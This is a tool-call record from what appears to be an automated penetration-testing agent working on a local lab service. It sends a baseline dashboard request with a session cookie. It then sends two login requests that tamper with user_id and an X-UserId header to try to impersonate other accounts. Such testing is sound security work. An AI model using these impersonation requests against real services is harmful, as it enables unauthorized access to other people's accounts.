# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"dashboard_as_test","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJaFA.Yh-0vlWXFXIVPGpm3_nNfp2Jll4"},"timeout":10,"url":"http://127.0.0.1:33049/dashboard"},"reason":"用 test 会话访问 dashboard 基线","tool_name":"do_http_request"},{"identifier":"login_userid_1","params":{"form":{"password":"test","user_id":"1","username":"test"},"headers":{"X-UserId":"1"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33049/password/test"},"reason":"把 user_id/X-UserId 改为 1 试探是否可冒充其他用户","tool_name":"do_http_request"},{"identifier":"login_userid_10000","params":{"form":{"password":"test","user_id":"10000","username":"test"},"headers":{"X-UserId":"10000"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33049/password/test"},"reason":"把 user_id 改为 10000 观察是否仍登录成功","tool_name":"do_http_request"}],"identifier":"dashboard_and_userid_probe"}
```

